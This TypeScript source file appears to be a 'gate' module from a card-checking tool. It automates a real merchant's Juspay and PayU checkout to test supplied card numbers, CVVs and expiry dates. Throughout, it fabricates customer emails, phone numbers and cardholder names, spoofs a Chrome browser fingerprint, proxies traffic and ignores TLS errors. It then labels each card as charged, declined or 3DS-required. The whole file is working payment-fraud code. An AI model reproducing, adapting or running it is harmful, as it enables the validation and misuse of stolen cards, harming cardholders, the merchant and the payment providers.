import { randomUUID } from "node:crypto";
import { Impit } from "impit";
import type { GateModule, GateResult } from "@/models/gate";
import { classifyMessage, classifyTxnsError, responses } from "@/gates/juspay/responses";
import { encryptPayuPayload } from "@/integrations/payu-encryption";

const origin = "https://pay.springpad.in";
const slug = "stock-market-using-ai-hindi-ga3";
const merchantId = "springpad";
const checkoutUrl = `${origin}/checkout/${slug}`;
const fallbackActionId = "7f0e448ff987b1e3c844d22b72c3ffe6a3c131921a";
const deploymentId = "dpl_7KRqBa4CKRPAkHmQcB7LFNkdTGnB";
const paymentPageOrigin = "https://payments.juspay.in";
const juspayApiOrigin = "https://api.juspay.in";
const payuOrigin = "https://api.payu.in";
const routeAttempts = 12;
const routeBudgetMs = 45_000;
const routeRetry = "ROUTE_RETRY";

function isBrokenRoute(url: string): boolean {
  const low = url.toLowerCase();
  return (
    low.includes("pg-transport.phonepe.com") ||
    low.includes("hdfcbankpayments.hdfc.bank.in") ||
    low.includes("smartgateway.hdfc.bank.in") ||
    low.includes("pluralpay.in/web/auth/landing") ||
    low.includes("paytmpayments.com") ||
    low.includes("api.cashfree.com/pg/view/gateway")
  );
}
const routerStateTree =
  "%5B%22%22%2C%7B%22children%22%3A%5B%22checkout%22%2C%7B%22children%22%3A%5B%5B%22slug%22%2C%22stock-market-using-ai-hindi-ga3%22%2C%22d%22%2Cnull%5D%2C%7B%22children%22%3A%5B%22__PAGE__%22%2C%7B%7D%2Cnull%2Cnull%2C49312%5D%7D%2Cnull%2Cnull%2C49252%5D%7D%2Cnull%2Cnull%2C49256%5D%7D%2Cnull%2Cnull%2C49240%5D";
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";
const timeoutMs = 60_000;
const maxSteps = 10;

const product = {
  id: "7aae7488-c301-4720-b16e-e62569f376e9",
  slug,
  name: "Stock Market using AI Hindi GA3",
};

const emailDomains = ["gmail.com", "outlook.com", "indigobook.com"];
const cardHolders = ["Rahul Sarkar", "Test User", "Michael Carter", "Sarah Bennett", "Daniel Reed"];

let cachedActionId: string | undefined;

function pick<T>(list: readonly T[]): T {
  return list[Math.floor(Math.random() * list.length)] as T;
}

function randomDigits(length: number): string {
  let out = "";
  for (let index = 0; index < length; index += 1) {
    out += String(Math.floor(Math.random() * 10));
  }
  return out;
}

function randomEmail(): string {
  return `u${randomDigits(10)}@${pick(emailDomains)}`;
}

function orderId(): string {
  const now = new Date();
  const pad = (value: number) => String(value).padStart(2, "0");
  const stamp = `${pad(now.getDate())}${pad(now.getMonth() + 1)}${String(now.getFullYear()).slice(-2)}`;
  const suffix = randomUUID().replace(/-/g, "").slice(0, 5).toUpperCase();
  return `SP2-${stamp}-${suffix}`;
}

function expMonth(month: number): string {
  return String(month).padStart(2, "0");
}

function expYear2(year: number): string {
  const value = String(year);
  return value.length >= 2 ? value.slice(-2) : value.padStart(2, "0");
}

function expYear4(year: number): string {
  const value = String(year);
  return value.length === 2 ? `20${value}` : value;
}

type HttpResponse = {
  readonly status: number;
  readonly url: string;
  readonly headers: Headers;
  readonly text: () => Promise<string>;
};

type Http = (url: string, init?: RequestInit) => Promise<HttpResponse>;

class GateFailure extends Error {
  readonly result: GateResult;
  constructor(result: GateResult) {
    super(result.response);
    this.result = result;
  }
}

function createHttp(proxyUrl: string | undefined): Http {
  const client = new Impit({
    browser: "chrome",
    proxyUrl,
    timeout: timeoutMs,
    ignoreTlsErrors: true,
  });
  return async (url, init = {}) => {
    const headers: Record<string, string> = {};
    if (init.headers) {
      for (const [key, value] of new Headers(init.headers).entries()) {
        headers[key] = value;
      }
    }
    const response = await client.fetch(url, {
      method: (init.method ?? "GET") as "GET" | "POST",
      headers,
      body: init.body as string | undefined,
      redirect: init.redirect,
    });
    return {
      status: response.status,
      url: response.url,
      headers: response.headers,
      text: () => response.text(),
    };
  };
}

type Json = Record<string, unknown>;

function asRecord(value: unknown): Json {
  return value && typeof value === "object" && !Array.isArray(value) ? (value as Json) : {};
}

function parseJson(text: string): Json {
  try {
    const parsed = JSON.parse(text) as unknown;
    return asRecord(parsed);
  } catch {
    return {};
  }
}

function parseHiddenFields(html: string): Map<string, string> {
  const fields = new Map<string, string>();
  for (const match of html.matchAll(/<input[^>]*>/gi)) {
    const tag = match[0];
    const name = tag.match(/name=["']([^"']+)["']/i)?.[1];
    const value = tag.match(/value=["']([^"']*)["']/i)?.[1] ?? "";
    if (name && !fields.has(name)) fields.set(name, value);
  }
  return fields;
}

function findForm(html: string): { action: string; method: string } | undefined {
  const match = html.match(/<form[^>]*action=["']([^"']+)["'][^>]*>/i);
  if (!match?.[1]) return undefined;
  const method = (/method=["']([^"']+)["']/i.exec(match[0])?.[1] ?? "GET").toUpperCase();
  return { action: match[1], method };
}

function resolveUrl(target: string, base: string): string {
  try {
    return new URL(target, base).toString();
  } catch {
    return target;
  }
}

function cleanText(html: string): string {
  return html
    .replace(/<script[\s\S]*?<\/script>/gi, " ")
    .replace(/<style[\s\S]*?<\/style>/gi, " ")
    .replace(/data:image\/[a-z]+;base64,[A-Za-z0-9+/=]+/g, " ")
    .replace(/<[^>]+>/g, " ")
    .replace(/&[a-z#0-9]+;/gi, " ")
    .replace(/\s+/g, " ")
    .trim();
}

function looksLikeChallenge(html: string, url: string): boolean {
  const lowUrl = url.toLowerCase();
  if (
    lowUrl.includes("cardinalcommerce") ||
    lowUrl.includes("hdfcbankpayments.hdfc.bank.in") ||
    lowUrl.includes("pluralpay.in/web/auth/landing") ||
    lowUrl.includes("methodurl.vcas.visa.com") ||
    lowUrl.includes("/challenge") ||
    lowUrl.includes("access-control-server") ||
    lowUrl.includes("stepup") ||
    lowUrl.includes("/acs")
  ) {
    return true;
  }
  try {
    const host = new URL(lowUrl).hostname;
    if (host.startsWith("acs.") || host.includes(".acs.")) {
      return true;
    }
  } catch {
    void 0;
  }
  if (
    /<form[^>]*action=["'][^"']*(cardinalcommerce|hdfcbankpayments\.hdfc\.bank\.in|methodurl\.vcas\.visa\.com)[^"']*["']/i.test(
      html,
    )
  ) {
    return true;
  }
  if (html.includes("PaReq") || html.includes("threeDSMethodData") || html.includes("threeDSServerTransID")) {
    return true;
  }
  const low = html.toLowerCase();
  return (
    low.includes("acs processing") ||
    low.includes("redirecting you to the bank") ||
    low.includes("access-control-server-challenge")
  );
}

function responseUrlError(url: string): string | undefined {
  try {
    const params = new URL(url).searchParams;
    for (const key of ["errorMessage", "error_message", "errorDescription", "message"]) {
      const value = params.get(key);
      if (value && value.trim()) return value;
    }
  } catch {
    return undefined;
  }
  return undefined;
}

function statusUrlResult(url: string): GateResult | undefined {
  try {
    const status = (new URL(url).searchParams.get("status") ?? "").trim().toLowerCase();
    if (!status) return undefined;
    if (status === "charged" || status === "captured" || status === "authorization_success" || status === "success") {
      return responses.charged("Charged ₹0.11");
    }
    if (status === "authorization_failed" || status === "failed" || status === "declined" || status === "authentication_failed") {
      return responses.declined("Authorization Failed");
    }
  } catch {
    return undefined;
  }
  return undefined;
}

function classifyTextPage(html: string, url: string, label: string): GateResult {
  if (looksLikeChallenge(html, url)) {
    return responses.approved("3DS Required");
  }
  const text = cleanText(html).slice(0, 240);
  if (/payment successful|successfully paid|thank you for your payment|order placed|payment confirmed/i.test(text)) {
    return responses.charged(label);
  }
  if (/declined|failed|incorrect|invalid|expired|cancelled|aborted|rejected|not enabled/i.test(text)) {
    const classified = classifyMessage(text);
    return classified.status !== "error" ? classified : responses.declined(text.slice(0, 160));
  }
  const classified = classifyMessage(text);
  if (classified.status !== "error") {
    return classified;
  }
  return responses.error(text || "Unclassified payment page");
}

async function payuBranch(
  http: Http,
  mihpayid: string,
  postedParams: string,
  card: { number: string; cvv: string; month: number; year: number },
  label: string,
): Promise<GateResult> {
  await http(`${payuOrigin}/public/`, {
    method: "POST",
    headers: {
      accept: "text/html,application/xhtml+xml",
      "content-type": "application/x-www-form-urlencoded",
      origin: juspayApiOrigin,
      referer: `${juspayApiOrigin}/`,
      "user-agent": userAgent,
    },
    body: new URLSearchParams({ mihpayid, postedParams }).toString(),
  });
  const cxResponse = await http(`${payuOrigin}/checkoutx?paymentId=${encodeURIComponent(mihpayid)}`, {
    headers: {
      accept: "application/json, text/plain, */*",
      "content-type": "application/json",
      origin: payuOrigin,
      referer: `${payuOrigin}/public/`,
      paymentid: mihpayid,
      "user-agent": userAgent,
    },
  });
  const cxText = await cxResponse.text();
  const cx = parseJson(cxText);
  const transaction = asRecord(cx.transaction);
  const merchant = asRecord(cx.merchant);
  const accessToken = typeof transaction.accessToken === "string" ? transaction.accessToken : "";
  const merchantId = typeof merchant.merchantId === "string" ? merchant.merchantId : "";
  if (!accessToken || !merchantId) {
    const message = [cx.error, cx.message, cx.errorMessage]
      .filter((value): value is string => typeof value === "string" && value.trim().length > 0)
      .join(" ");
    if (message) return classifyMessage(message);
    return responses.error("PayU session details missing");
  }
  const baseMihpayid =
    typeof transaction.baseMihpayid === "string" ? transaction.baseMihpayid : mihpayid;
  const payPayload = {
    window3DUsed: false,
    userAgent,
    name: "CreditCard",
    bankCode: "CC",
    accessToken,
    paymentId: mihpayid,
    broker: "PAYU",
    baseMihpayid,
    additionalFields: {
      quickPayRank: 2,
      checkoutPageOption: "/cards",
      field1: "paymentOptions",
      field2: "nb,Cards,upi",
      language: "en",
    },
    cardNumber: card.number,
    cvv: card.cvv,
    validThrough: `${expMonth(card.month)}/${expYear4(card.year)}`,
    storeCard: false,
    mobileNumber: "",
    ownerName: pick(cardHolders),
  };
  const { encryptedBody, encryptionKey } = encryptPayuPayload(payPayload);
  const payResponse = await http(`${payuOrigin}/checkoutx/payments`, {
    method: "POST",
    headers: {
      accept: "application/json, text/plain, */*",
      "content-type": "application/json",
      origin: payuOrigin,
      referer: `${payuOrigin}/public/`,
      paymentid: mihpayid,
      accesstoken: accessToken,
      mid: merchantId,
      "user-agent": userAgent,
      "x-payu-encryption-key": encryptionKey,
    },
    body: JSON.stringify({ encryptedBody }),
  });
  const payText = await payResponse.text();
  const pay = parseJson(payText);
  if (payResponse.status === 401 || payResponse.status === 417 || payResponse.status >= 500) {
    throw new RouteRetry();
  }
  const errorText = [
    pay.error,
    pay.error_Message,
    pay.errorMessage,
    pay.description,
    pay.message,
    pay.errorCode,
  ]
    .filter((value): value is string => typeof value === "string" && value.trim().length > 0)
    .join(" ");
  if (errorText) {
    return classifyMessage(errorText);
  }
  const status = typeof pay.status === "string" ? pay.status.toLowerCase() : "";
  if (status === "success" || status === "captured") {
    return responses.charged(label);
  }
  if (typeof pay.acsTemplate === "string" && pay.acsTemplate) {
    let decoded = "";
    try {
      decoded = Buffer.from(pay.acsTemplate, "base64").toString("utf8");
    } catch {
      return responses.error("Invalid 3DS template");
    }
    if (looksLikeChallenge(decoded, "")) {
      return responses.approved("3DS Required");
    }
    const classified = classifyMessage(cleanText(decoded).slice(0, 240));
    if (classified.status !== "error") return classified;
    return responses.approved("3DS Required");
  }
  const description = cleanText(payText).slice(0, 240);
  const classified = classifyMessage(description);
  if (classified.status !== "error") return classified;
  return responses.error("Unclassified payment response");
}

function fillBrowserFields(fields: Map<string, string>): void {
  const values: Record<string, string> = {
    screenWidth: "1536",
    screenHeight: "864",
    colorDepth: "24",
    language: "en-US",
    isJavaEnabled: "false",
    isJavascriptEnabled: "true",
    timeDifferenceMinutes: String(new Date().getTimezoneOffset()),
  };
  for (const [name, value] of Object.entries(values)) {
    if (fields.has(name)) fields.set(name, value);
  }
}

class RouteRetry extends Error {
  constructor() {
    super(routeRetry);
  }
}

async function followHtml(
  http: Http,
  initialHtml: string,
  initialUrl: string,
  card: { number: string; cvv: string; month: number; year: number },
  label: string,
): Promise<GateResult> {
  let html = initialHtml;
  let currentUrl = initialUrl;
  for (let step = 0; step < maxSteps; step += 1) {
    if (isBrokenRoute(currentUrl)) {
      throw new RouteRetry();
    }
    const statusResult = statusUrlResult(currentUrl);
    if (statusResult) {
      return statusResult;
    }
    const urlError = responseUrlError(currentUrl);
    if (urlError) {
      return classifyMessage(urlError);
    }
    if (looksLikeChallenge(html, currentUrl)) {
      return responses.approved("3DS Required");
    }
    const form = findForm(html);
    if (!form) {
      return classifyTextPage(html, currentUrl, label);
    }
    const action = resolveUrl(form.action, currentUrl);
    const lowAction = action.toLowerCase();

    if (
      lowAction.includes("cardinalcommerce") ||
      lowAction.includes("methodurl.vcas.visa.com") ||
      lowAction.includes("hdfcbankpayments.hdfc.bank.in")
    ) {
      throw new RouteRetry();
    }

    if (lowAction.includes(`${payuOrigin}/public`)) {
      const fields = parseHiddenFields(html);
      const mihpayid = fields.get("mihpayid") ?? action.split("/#/")[1] ?? "";
      return payuBranch(http, mihpayid, fields.get("postedParams") ?? "", card, label);
    }

    if (isBrokenRoute(action)) {
      throw new RouteRetry();
    }

    if (lowAction.includes("/v2/pay/response")) {
      const err = responseUrlError(action);
      if (err) return classifyMessage(err);
      const confirm = await http(action, {
        headers: {
          accept: "text/html,application/xhtml+xml",
          referer: currentUrl,
          "user-agent": userAgent,
        },
      });
      const confirmHtml = await confirm.text();
      const confirmText = cleanText(confirmHtml);
      if (/success|paid|completed|thank you/i.test(confirmText)) {
        return responses.charged(label);
      }
      const fallback = classifyTextPage(confirmHtml, confirm.url || action, label);
      return fallback.status === "error" ? responses.approved("Awaiting Confirmation") : fallback;
    }

    const requestFields = parseHiddenFields(html);
    const isPaytm = lowAction.includes("theia/api/v1/processTransaction");
    if (lowAction.includes("pg-transport.phonepe.com")) {
      fillBrowserFields(requestFields);
    }
    const isPost = form.method === "POST";
    const submitted = await http(action, {
      method: isPost ? "POST" : "GET",
      redirect: "manual",
      headers: {
        accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "accept-language": "en-US,en;q=0.9",
        ...(isPost ? { "content-type": "application/x-www-form-urlencoded" } : {}),
        ...(isPaytm ? { origin: juspayApiOrigin } : {}),
        referer: currentUrl,
        "upgrade-insecure-requests": "1",
        "user-agent": userAgent,
      },
      body: isPost ? new URLSearchParams(requestFields).toString() : undefined,
    });
    const location = submitted.headers.get("location");
    const bodyHtml = await submitted.text();
    if (location) {
      const next = resolveUrl(location, action);
      const followed = await http(next, {
        redirect: "manual",
        headers: {
          accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
          "accept-language": "en-US,en;q=0.9",
          referer: action,
          "user-agent": userAgent,
        },
      });
      const nextLocation = followed.headers.get("location");
      currentUrl = nextLocation ? resolveUrl(nextLocation, next) : followed.url || next;
      html = await followed.text();
      continue;
    }
    html = bodyHtml;
    currentUrl = action;
  }
  return responses.error("Too many redirect steps");
}

type Session = {
  readonly orderId: string;
  readonly clientAuthToken: string;
  readonly customerId: string;
};

async function discoverActionId(http: Http): Promise<string> {
  if (cachedActionId) return cachedActionId;
  try {
    const pageResponse = await http(checkoutUrl, {
      headers: {
        accept: "text/html,application/xhtml+xml",
        "user-agent": userAgent,
      },
    });
    const html = await pageResponse.text();
    const chunkUrls = [...new Set([...html.matchAll(/src="([^"]+\.js[^"]*)"/g)].map((m) => m[1] ?? ""))]
      .filter((src) => src.startsWith("/_next"))
      .slice(0, 60);
    for (const src of chunkUrls) {
      try {
        const jsResponse = await http(`${origin}${src}`, {
          headers: { accept: "*/*", "user-agent": userAgent },
        });
        const js = await jsResponse.text();
        const match = js.match(/createServerReference\)\("([0-9a-f]{40,44})"[^)]{0,160}?"JuspayProvider"/);
        if (match?.[1]) {
          cachedActionId = match[1];
          return match[1];
        }
      } catch {
        void 0;
      }
    }
  } catch {
    void 0;
  }
  return fallbackActionId;
}

async function createOrder(http: Http): Promise<Session> {
  const actionId = await discoverActionId(http);
  const email = randomEmail();
  const customerMobile = `+916${randomDigits(9)}`;
  const orderReference = orderId();
  const contact = {
    name: pick(cardHolders),
    email,
    phone: customerMobile,
    acceptedTerms: false,
  };
  const utmData = {
    utm_source: "ga3",
    utm_medium: "News",
    utm_campaign: "24173113578",
    utm_term: "",
    utm_content: "",
  };
  const payload = [
    contact,
    orderReference,
    product,
    {
      amount: { price_amount: 1089, price_currency: "INR", price_scale: 2 },
      tax: { price_amount: 166, price_currency: "INR", price_scale: 2 },
    },
    utmData,
    slug,
    { id: "", price: { price_amount: 0, price_currency: "INR", price_scale: 2 }, isSelected: false },
  ];

  const actionResponse = await http(checkoutUrl, {
    method: "POST",
    headers: {
      accept: "text/x-component",
      "accept-language": "en-US,en;q=0.9",
      "content-type": "text/plain;charset=UTF-8",
      origin,
      referer: checkoutUrl,
      "next-action": actionId,
      "next-router-state-tree": routerStateTree,
      "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
      "sec-ch-ua-mobile": "?0",
      "sec-ch-ua-platform": '"Windows"',
      "sec-fetch-dest": "empty",
      "sec-fetch-mode": "cors",
      "sec-fetch-site": "same-origin",
      "user-agent": userAgent,
      "x-deployment-id": deploymentId,
    },
    body: JSON.stringify(payload),
  });
  const redirect = actionResponse.headers.get("x-action-redirect");
  await actionResponse.text();
  if (!redirect) {
    if (actionId !== fallbackActionId) {
      cachedActionId = undefined;
    }
    throw new GateFailure(responses.error(`Checkout order failed (${actionResponse.status})`));
  }
  const payPageUrl = redirect.split(";")[0] ?? "";
  const payPageResponse = await http(payPageUrl, {
    headers: {
      accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
      referer: `${origin}/`,
      "user-agent": userAgent,
    },
  });
  const payPageHtml = await payPageResponse.text();
  const embedded = payPageHtml.match(/window\.ssr_payload=JSON\.parse\(decodeURIComponent\('([^']+)'\)\)/)?.[1];
  if (!embedded) {
    throw new GateFailure(responses.error("Payment session missing"));
  }
  let decoded: string;
  try {
    decoded = decodeURIComponent(embedded);
  } catch {
    throw new GateFailure(responses.error("Invalid payment session"));
  }
  const payloadJson = parseJson(decoded);
  const processPayload = asRecord(asRecord(payloadJson.processPayload).payload);
  const initPayload = asRecord(asRecord(payloadJson.initPayload).payload);
  const clientAuthToken =
    typeof processPayload.clientAuthToken === "string"
      ? processPayload.clientAuthToken
      : typeof initPayload.clientAuthToken === "string"
        ? initPayload.clientAuthToken
        : "";
  const customerId =
    typeof processPayload.customerId === "string" ? processPayload.customerId : email;
  const pageOrderId =
    typeof processPayload.orderId === "string" ? processPayload.orderId : orderReference;
  if (!clientAuthToken) {
    throw new GateFailure(responses.error("Payment token missing"));
  }
  return {
    orderId: pageOrderId,
    clientAuthToken,
    customerId,
  };
}

async function fetchCardBin(
  http: Http,
  session: Session,
  cardNumber: string,
  sessionId: string,
): Promise<string> {
  const bin = cardNumber.slice(0, 9);
  const url = new URL(`${juspayApiOrigin}/cardbins/${bin}`);
  url.searchParams.set("options.check_direct_otp_support", "true");
  url.searchParams.set("merchant_id", merchantId);
  url.searchParams.set("options.check_mandate_support", "true");
  url.searchParams.set("options.check_tokenize_support", "true");
  url.searchParams.set("options.check_moto_support", "true");
  url.searchParams.set("options.check_rewards_support", "true");
  url.searchParams.set("options.get_consent_category", "true");
  url.searchParams.set("customer_id", session.customerId);
  url.searchParams.set("client_auth_token", session.clientAuthToken);
  const response = await http(url.toString(), {
    headers: {
      accept: "*/*",
      "accept-language": "en-US,en;q=0.9",
      origin: paymentPageOrigin,
      referer: `${paymentPageOrigin}/`,
      "user-agent": userAgent,
      "x-jp-merchant-id": merchantId,
      "x-merchantid": merchantId,
      "x-orderid": session.orderId,
      "x-routing-id": session.customerId,
      "x-session-id": sessionId,
    },
  });
  const payload = parseJson(await response.text());
  return typeof payload.brand === "string" && payload.brand ? payload.brand : "VISA";
}

async function createTransaction(
  http: Http,
  session: Session,
  brand: string,
  amount: string,
  card: { number: string; cvv: string; month: number; year: number },
  sessionId: string,
): Promise<GateResult | string> {
  const metadata = JSON.stringify({
    pp_mode: "RELEASE",
    payment_channel: "WEB",
    part_payment_info: JSON.stringify({
      selected_plan_type: null,
      selected_plan_id: null,
      selected_part_number: null,
    }),
    microapp: "hyperpay",
    cred_offer_data: [],
  });
  const body = new URLSearchParams({
    save_to_locker: "false",
    redirect_after_payment: "true",
    payment_method_type: "CARD",
    payment_method: brand.trim().toUpperCase() || "VISA",
    payment_channel: "WEB",
    order_id: session.orderId,
    offer_token: "",
    name_on_card: "",
    metadata,
    merchant_id: merchantId,
    language: "english",
    format: "json",
    discountedAmount: amount,
    client_auth_token: session.clientAuthToken,
    card_security_code: card.cvv,
    card_number: card.number,
    card_exp_year: expYear2(card.year),
    card_exp_month: expMonth(card.month),
    auth_type: "THREE_DS",
    additional_payment_details: "[]",
    add_merchant_return_url: "true",
    payment_page_client_id: merchantId,
  });
  const response = await http(`${paymentPageOrigin}/wapi/txns`, {
    method: "POST",
    headers: {
      accept: "*/*",
      "accept-language": "en-US,en;q=0.9",
      "content-type": "application/x-www-form-urlencoded",
      origin: paymentPageOrigin,
      referer: `${paymentPageOrigin}/`,
      "sdk-app-name": "unknown_appname",
      "sdk-client-id": merchantId,
      "sdk-dotp-support": "false",
      "sdk-godel-build-version": "unknown_build",
      "sdk-godel-version": "3.63.0",
      "sdk-mandate-support": "false",
      "sdk-os": "WEB",
      "sdk-ppflow": "paymentpage,PP_NEW",
      "sdk-redirection-flow": "true",
      "sdk-tokenisation-support": "false",
      "sdk-user-agent": userAgent,
      "sdk-version-ec": "3.47.4",
      "sdk-version-ec-config": "1.51.1",
      "sdk-version-hyperos": "1.0.0-hyper-core-web.57",
      "sdk-version-hyperos-config": "68031627120345156-patch-1.73.8",
      "sdk-version-hyperos-tracker": "2.3.0",
      "sdk-version-hyperpay": "4.113.10-release-20250602.6",
      "sdk-version-hyperpay-config": "1.51.1",
      "sdk-version-hyperpay-icons": "1.51.1",
      "sdk-version-hyperpay-strings": "1.51.1",
      "sdk-version-upiintent": "4.18.1",
      "sdk-version-upiintent-config": "1.51.1",
      "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
      "sec-ch-ua-mobile": "?0",
      "sec-ch-ua-platform": '"Windows"',
      "sec-fetch-dest": "empty",
      "sec-fetch-mode": "cors",
      "sec-fetch-site": "same-origin",
      "user-agent": userAgent,
      "x-idempotency-key": randomUUID(),
      "x-jp-merchant-id": merchantId,
      "x-merchantid": merchantId,
      "x-orderid": session.orderId,
      "x-routing-id": session.customerId,
      "x-session-id": sessionId,
    },
    body: body.toString(),
  });
  const text = await response.text();
  if (response.status >= 400 || !text.includes("authentication")) {
    return classifyTxnsError(response.status, text);
  }
  const payload = parseJson(text);
  const payment = asRecord(payload.payment);
  const authentication = asRecord(payment.authentication);
  const authUrl = typeof authentication.url === "string" ? authentication.url : "";
  if (!authUrl) {
    return responses.error("Authentication url missing");
  }
  return authUrl;
}

export const gate: GateModule = {
  command: "jsp2",
  category: "charge",
  async check({ card, parsedProxy }) {
    const http = createHttp(parsedProxy?.url);
    const startedAt = performance.now();
    let lastFallback: GateResult | undefined;
    for (let attempt = 0; attempt < routeAttempts; attempt += 1) {
      if (performance.now() - startedAt > routeBudgetMs) break;
      try {
        const session = await createOrder(http);
        const sessionId = randomUUID().replace(/-/g, "");
        const brand = await fetchCardBin(http, session, card.number, sessionId);
        const label = "Charged ₹0.11";
        const transaction = await createTransaction(http, session, brand, "10.89", card, sessionId);
        if (typeof transaction !== "string") {
          return transaction;
        }
        const started = await http(transaction, {
          headers: {
            accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "accept-language": "en-US,en;q=0.9",
            referer: `${paymentPageOrigin}/`,
            "user-agent": userAgent,
          },
        });
        const location = started.headers.get("location");
        const startUrl = location ? resolveUrl(location, transaction) : started.url || transaction;
        return await followHtml(http, await started.text(), startUrl, card, label);
      } catch (error) {
        if (error instanceof RouteRetry) {
          continue;
        }
        if (error instanceof GateFailure) {
          lastFallback = error.result;
          continue;
        }
        const message = error instanceof Error ? error.message : "Gate request failed";
        lastFallback = responses.error(message);
      }
    }
    return lastFallback ?? responses.error("All routes unavailable");
  },
};